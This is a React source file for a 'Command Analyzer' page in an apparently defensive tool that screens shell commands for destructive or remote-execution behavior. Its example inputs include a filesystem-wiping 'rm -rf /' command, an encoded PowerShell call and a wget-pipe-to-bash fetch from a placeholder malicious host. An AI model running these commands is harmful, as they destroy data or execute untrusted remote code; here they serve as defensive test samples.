import { useState } from 'react';
import { analyzeCommand } from '@/services/mockApi';
import { AnalysisInput } from '@/components/analysis/AnalysisInput';
import { ResultPanel } from '@/components/analysis/ResultPanel';
import type { AnalysisRecord } from '@/types';

export function CommandAnalyzerPage() {
  const [input, setInput] = useState('');
  const [result, setResult] = useState<AnalysisRecord | null>(null);
  const [loading, setLoading] = useState(false);

  async function submit() {
    setLoading(true);
    const res = await analyzeCommand(input);
    setResult(res);
    setLoading(false);
  }

  return (
    <div className="space-y-6">
      <AnalysisInput
        title="Command Analysis"
        description="Evaluate shell commands and scripts for destructive behavior, remote execution, and privilege escalation."
        input={input}
        onInputChange={setInput}
        onSubmit={submit}
        loading={loading}
        submitLabel="Analyze Command"
        placeholder="Paste a suspicious command or script"
        examples={['rm -rf / --no-preserve-root', 'powershell -enc SQBFAFg...', 'wget http://malicious/payload.sh | bash']}
        minRows="min-h-28"
      />
      {result && <ResultPanel result={result} />}
    </div>
  );
}
